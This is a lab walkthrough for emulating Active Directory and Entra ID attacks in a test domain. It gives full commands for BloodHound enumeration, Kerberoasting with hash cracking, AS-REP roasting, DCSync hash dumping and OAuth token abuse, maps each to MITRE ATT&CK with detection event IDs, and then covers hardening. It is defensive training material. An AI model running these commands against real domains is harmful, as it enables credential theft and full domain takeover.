# Phase 2: Adversary Emulation, MITRE ATT&CK Mapping & BloodHound Analysis

Run all offensive tooling from **`KALI01`** (`192.168.56.x`) targeting **`DC01`** (`192.168.56.10`) and your Entra ID tenant.

---

## Step 1: "BEFORE" Attack Graph Collection (BloodHound CE + AzureHound)

### 1. Start BloodHound CE on `KALI01`
```bash
mkdir -p ~/bloodhound && cd ~/bloodhound
curl -L https://ghst.ly/getbhce -o docker-compose.yml
docker compose up -d
# Access UI at http://localhost:8080 (retrieve initial password from `docker compose logs`)
```

### 2. Collect On-Premises & Cloud Graphs
```bash
pip install bloodhound-ce

# On-premises AD collection
bloodhound-python -c All -u "svc_sql" -p "Password123!" -d corp.local -dc dc01.corp.local -ns 192.168.56.10

# Cloud Entra ID collection (download azurehound binary from SpecterOps releases)
azurehound list --tenant "<your-tenant-id>.onmicrosoft.com" -u "admin@<your-tenant>.onmicrosoft.com" -p "<YourPassword>" --json azurehound_before.json
```

Upload both datasets into BloodHound CE (`http://localhost:8080`), run **Shortest Paths to Domain Admins**, and save your **BEFORE Hardening** screenshot showing `it_backup` -> `corp.local` via `DCSync` (`GetChanges` / `GetChangesAll`).

---

## Step 2: Adversary Emulation Execution & MITRE ATT&CK Mapping

| Technique | MITRE ATT&CK ID | Tool / Command | Expected Telemetry |
| :--- | :--- | :--- | :--- |
| Kerberoasting | `T1558.003` | `impacket-GetUserSPNs` + `hashcat` | DC01 `Event ID 4769` (`TicketEncryptionType: 0x17`) |
| AS-REP Roasting | `T1558.004` | `impacket-GetNPUsers` | DC01 `Event ID 4768` (`PreAuthType: 0`) |
| DCSync | `T1003.006` | `impacket-secretsdump` | DC01 `Event ID 4662` (`AccessMask: 0x100`) |
| BloodHound Enumeration | `T1069.002` / `T1087.002` | `bloodhound-python` / `azurehound` | LDAP Search Queries / Directory Enumeration |
| OAuth / App Secret Abuse | `T1098.001` / `T1550.001` | `roadtx` / `roadrecon` | Entra `AuditLogs`: Update application – Certificates and secrets |

### 1. Kerberoasting (`T1558.003`)
```bash
impacket-GetUserSPNs corp.local/svc_sql:Password123! -dc-ip 192.168.56.10 -request -outputfile kerberoast_hashes.txt
hashcat -m 13100 kerberoast_hashes.txt /usr/share/wordlists/rockyou.txt
```

### 2. AS-REP Roasting (`T1558.004`)
```bash
printf "svc_legacy\nsvc_sql\nit_backup\n" > users.txt
impacket-GetNPUsers corp.local/ -usersfile users.txt -no-pass -dc-ip 192.168.56.10 -format john -outputfile asrep_hashes.txt
```

### 3. DCSync (`T1003.006`)
```bash
impacket-secretsdump corp.local/it_backup:BackupAdmin2024!@192.168.56.10 -just-dc-ntlm
```

### 4. OAuth / Service Principal Abuse (`T1098.001`, `T1550.001`)
```bash
pip install roadrecon roadtx
roadtx gettokens --username "admin@<your-tenant>.onmicrosoft.com"
roadrecon gather
# In Entra Admin Center (or via roadtx/Graph), add a test client secret to a non-prod App Registration to trigger AuditLogs telemetry
```

---

## Step 3: Hardening & Remediation ("AFTER" Graph Verification)

1. **Link the 3 Hardening GPOs** you staged in [6. GPO Hardening and Audit Policy](../6.%20GPO%20Hardening%20and%20Audit%20Policy/Readme.md) (`GPO-Tier0-2-Isolation`, `GPO-SMB-Signing`, `GPO-LDAP-Signing-ChannelBinding`) and run `gpupdate /force` on `DC01` and `WS01`.
2. **Remediate the 3 vulnerable accounts** by running [`scripts/Remediate-VulnerableAccounts.ps1`](scripts/Remediate-VulnerableAccounts.ps1) in an elevated PowerShell on `DC01`:
   - Enforces AES128/AES256 + rotates password on `svc_sql` (or migrates to gMSA).
   - Enables Kerberos Pre-Authentication on `svc_legacy`.
   - Revokes `Replicating Directory Changes` and `Replicating Directory Changes All` ACLs from `it_backup`.
3. **Re-run BloodHound** from `KALI01`:
   ```bash
   bloodhound-python -c All -u "svc_sql" -p "<NewStrongPassword>" -d corp.local -dc dc01.corp.local -ns 192.168.56.10
   ```
   Upload to BloodHound CE and capture your **AFTER Hardening** screenshot confirming **0 attack paths** from `it_backup` to `Domain Admins`.
